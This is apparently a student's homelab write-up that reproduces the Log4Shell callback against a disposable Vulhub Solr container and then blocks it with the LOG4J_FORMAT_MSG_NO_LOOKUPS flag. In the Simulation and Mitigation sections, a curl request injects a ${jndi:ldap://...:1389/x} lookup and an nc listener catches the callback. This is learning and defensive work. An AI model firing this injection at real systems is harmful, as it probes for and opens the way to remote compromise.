# Log4Shell Lab

Isolated Docker lab: two Ubuntu workstations, a Kali operator, and a known-vulnerable Apache Solr 8.11.0 target from [Vulhub](https://github.com/vulhub/vulhub).

**Authorized homelab only.** This is not a scan of, or an attack against, any system I do not own.

I used this write-up to record **callback evidence** for [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) (Log4Shell), then a **lookup-disable** setting so the Kali listener gets no callback. I did not demonstrate remote code execution.

---

## Purpose

Build a small lab I can tear down: private networks, a disposable target, and evidence I can explain without overstating it.

---

## Docker environment

I looked this up in the Docker networking docs: `docker run` with no `--network` joins the default network named **`bridge`**, not a custom net like `h1-sandbox`. My Ubuntu workstations sit on `h1-sandbox`. `attacker` and `solr-lab` ended up on `bridge` because I started both without `--network`.

If I later put Kali on `h1-sandbox`, those Ubuntu boxes would be on the same virtual LAN as whatever traffic Kali sends.

```mermaid
flowchart LR
  subgraph host["Docker host"]
    ui["browser :8983"]
  end
  ui -->|"-p 8983:8983"| solr

  subgraph br["bridge · default"]
    kali["attacker  172.17.0.3"]
    solr["solr-lab  172.17.0.2<br/>Solr :8983"]
  end

  subgraph sb["h1-sandbox"]
    u1["ubuntu-container"]
    u2["ubuntu-container-2"]
    u1 --- u2
  end
```

| Name | Network | Role |
| --- | --- | --- |
| `ubuntu-container` / `ubuntu-container-2` | `h1-sandbox` | Generic Linux workstations |
| `attacker` | `bridge` (`172.17.0.3`) | Kali operator |
| `solr-lab` | `bridge` (`172.17.0.2`) | Vulnerable Solr 8.11.0 |
| host `:8983` | publish | Browser access to Solr Admin |

Docker can hand out new IPs after a recreate, so I re-check them.

### Images

| Tool | Role |
| --- | --- |
| Docker / `bridge` / `h1-sandbox` | Isolation and addressing |
| Ubuntu 24.04 | Workstations |
| Kali (`kalilinux/kali-last-release`) | Operator |
| Solr 8.11.0 + Log4j 2.14.1 | Target + logging library Solr already ships |
| `curl` / `nc` | HTTP request / listen for a callback |

Ubuntu:

```dockerfile
FROM ubuntu:24.04
RUN apt-get update && \
    apt-get install -y curl vim iputils-ping net-tools && \
    apt-get clean
CMD ["/bin/bash"]
```

Kali (`docker build -t kali .`):

```dockerfile
FROM kalilinux/kali-last-release:latest
ENV DEBIAN_FRONTEND=noninteractive
RUN apt update && apt upgrade -y && \
    apt install -y curl iputils-ping nmap netcat-traditional && \
    apt clean && rm -rf /var/lib/apt/lists/*
CMD ["/bin/bash"]
```

From Docker’s image docs, `CMD ["/bin/bash"]` is what `docker run` starts as the main process. `docker exec -it attacker /bin/bash` starts another shell in a container that is already running. I had that backwards at first.

I also mixed up localhost and the publish bind. Visiting `http://localhost:8983` is only how I choose to connect. `-p 8983:8983` still listens on every host interface. `-p 127.0.0.1:8983:8983` is loopback only. Traffic from Kali to Solr on `bridge` does not use that host publish.

### Bring-up

```bash
docker pull vulhub/solr:8.11.0
docker run -d --name solr-lab -p 8983:8983 vulhub/solr:8.11.0

docker build -t kali .
docker run -it --name attacker kali
```

Workstations stay on `h1-sandbox` (I created that network separately). On Kali, `ip a` failed. I looked it up: that command comes from **`iproute2`**, which this image did not install. `hostname -I` gave `172.17.0.3`. Solr was `172.17.0.2`.

---

## Simulation

```bash
TARGET=172.17.0.2
KALI=172.17.0.3

nc -lvnp 1389
curl -g -v "http://$TARGET:8983/solr/admin/cores?foo=\${jndi:ldap://$KALI:1389/x}"
```

I had to look up `-g`: without it, curl treats `{}` as globbing. **1389** is just the port I bound `nc` on. LDAP’s usual port is **389**. Labs often use 1389 so they are not fighting a real directory service.

| Evidence | What I took from it |
| --- | --- |
| `HTTP/1.1 200 OK` + `demo` core JSON | Solr answered the admin API. That is not proof of Log4Shell. |
| `Connection #0 ... left intact` | HTTP keep-alive on **8983**. Still not the callback. |
| `nc`: `connect ... from 172.17.0.2` | Solr opened a connection to Kali:1389. That is the proof. |
| Binary junk on `nc` | LDAP-looking bytes hitting a dummy listener. Not a shell. |

---

## How it worked

I had to separate **two conversations**:

1. I call Solr on **8983** (HTTP).
2. Solr calls me on **1389** (JNDI/LDAP callback).

```
Me  ──HTTP──►  Solr :8983     I started this  (200 JSON)
Me  :1389  ◄──LDAP──  Solr     Solr started this  (callback)
```

The picture that finally stuck for me: Solr is a shop. Port **8983** is the front counter. Log4j is the guestbook in the back. Kali’s `nc` on **1389** is my phone, already on.

I still asked a normal counter question (`/solr/admin/cores`). Hidden in that question is a note. Old Log4j treats that note as “call this number.”

- The clerk still hands me a receipt: HTTP **200** and core JSON. Same kind of receipt as a clean visit. That is not the guestbook, and not proof of Log4Shell.
- In the back, the guestbook picks up the shop’s phone and dials me. `nc` shows `connect from 172.17.0.2`. That is the callback.

I did not send Solr a special “JNDI API.” I sent ordinary HTTP. From what I read, **JNDI** is Java Naming and Directory Interface (Java’s phone book). **LDAP** (Lightweight Directory Access Protocol) is one way to ask a directory for a name. Log4j saw a **JNDI lookup** in text it logged, so the Solr process became a **client** and asked my port 1389 for that name.

That is also why this is easy to miss. The receipt can look fine while the shop is already calling out. If you only alert on HTTP errors, you stay quiet. What people look for instead is outbound traffic, odd log strings, and unexpected connections.

**What this is not** (things I mixed up, then looked up):

- Not `shell://` or SSH on port **22**. JNDI lookup URLs in this bug are things like LDAP, RMI, or DNS, not a shell URL.
- Not pasting a Java program into the Solr URL. The counter question is still “call this number.” If code ever ran, it would be the **answer** to Solr’s call, not the HTTP query.
- Not a supply-chain *attack* (nobody planted a trojaned update). It is a **transitive dependency** bug in Log4j, which Solr already shipped.
- `nc` only proves the phone rang. A real attacker would run something that actually speaks LDAP (people call that a callback or C2 listener). I did not build that.

The same guestbook behavior can fire from anything an app logs (headers, usernames, search boxes), not only this Solr URL. A callback can also carry small extra values in the lookup. On some old JDKs, a real directory answer could try to load code. I only proved the call-out.

### Direct vs transitive

I looked up how scanners talk about dependency trees. The tree is parent to child (deeper), not a sideways hop. Transitive means **under** Solr, not beside it.

```text
this lab
 └── Solr 8.11.0          direct  (I chose to run this)
      └── Log4j 2.14.1    transitive / indirect  (Solr pulled this in)
```

| Term | Meaning | Here |
| --- | --- | --- |
| **Direct dependency vulnerability** | CVE in the package I chose to run | Would be a Solr-core bug. Not this CVE. |
| **Transitive dependency vulnerability** | CVE in something that package pulled in | Log4Shell. Log4j under Solr. |

OWASP’s name for the same idea (A06:2021) is **vulnerable and outdated components**.

---

## Mitigation

Two ways to protect Log4j, from the Apache / incident write-ups I read:

1. **Upgrade** the library to a patched release (the real fix).
2. Set a **flag** that turns off the JNDI lookup feature.

During Log4Shell, newer Log4j builds were not out yet, so teams used mitigations: a setting that blocks the lookup while you wait for a patch.

This lab uses option 2 on the **same** `vulhub/solr:8.11.0` image. The image is still old. The flag tells Log4j not to treat `${jndi:...}` as an instruction.

```bash
docker stop solr-lab
docker rm solr-lab

docker run -d --name solr-lab-patch -p 8983:8983 \
  -e LOG4J_FORMAT_MSG_NO_LOOKUPS=true \
  vulhub/solr:8.11.0

docker inspect -f '{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}' solr-lab-patch
```

Inspect **after** the new container is running. Recreate assigns a new IP, so `TARGET` has to be that address, not the old `172.17.0.2`.

`-e LOG4J_FORMAT_MSG_NO_LOOKUPS=true` is the Log4j 2.10 to 2.14.1 environment switch. I found the same value can go in a Solr image so I do not pass `-e` every time:

```dockerfile
FROM vulhub/solr:8.11.0
ENV LOG4J_FORMAT_MSG_NO_LOOKUPS=true
```

Build and run that image as `solr-lab-patch`. It has to be the **Solr** Dockerfile, not Kali or Ubuntu. `-e` is the quick hotfix (no rebuild). `ENV` in the image is the same flag, saved in the image.

From Kali, same listener and same shape of request, new Solr IP:

```bash
TARGET=<solr-lab-patch-ip>
KALI=<kali-ip>

curl -g -v "http://$TARGET:8983/solr/admin/cores?foo=\${jndi:ldap://$KALI:1389/x}"
```

After that `curl`, Kali’s listener stayed idle. No second line, no peer IP:

```text
┌──(root㉿5d623fd562d7)-[/]
└─# nc -lvnp 1389
listening on [any] 1389 ...
```

The JSON / HTTP 200 is the same kind of response as before the flag, and as a clean `/solr/admin/cores` call. That body is the **legitimate admin API**. It is not “the log” and it is not Log4Shell exfil. The `${jndi:...}` string was extra text hidden inside that normal-looking request.

**`nc` is what shows the hidden part failed.** Before the flag it printed `connect ... from 172.17.0.2`. After the flag it never leaves `listening`, so Solr did not place the LDAP call and nothing came back on 1389. The API still answers. The lookup does not dial out.

---

## Skills

- Custom Kali image, dockerfile tuning, custom container creation, network segmentation (default `bridge` vs `h1-sandbox`)
- Callback evidence vs a healthy HTTP 200
- Log4Shell as a **transitive** Log4j CVE, not a direct Solr bug and not proven RCE
- Mitigation with `LOG4J_FORMAT_MSG_NO_LOOKUPS` vs waiting for a library upgrade

## Author

**Eric Lee** · cybersecurity student, AECC Network Intern
University of Arkansas-Pulaski Technical College - Class of 2026
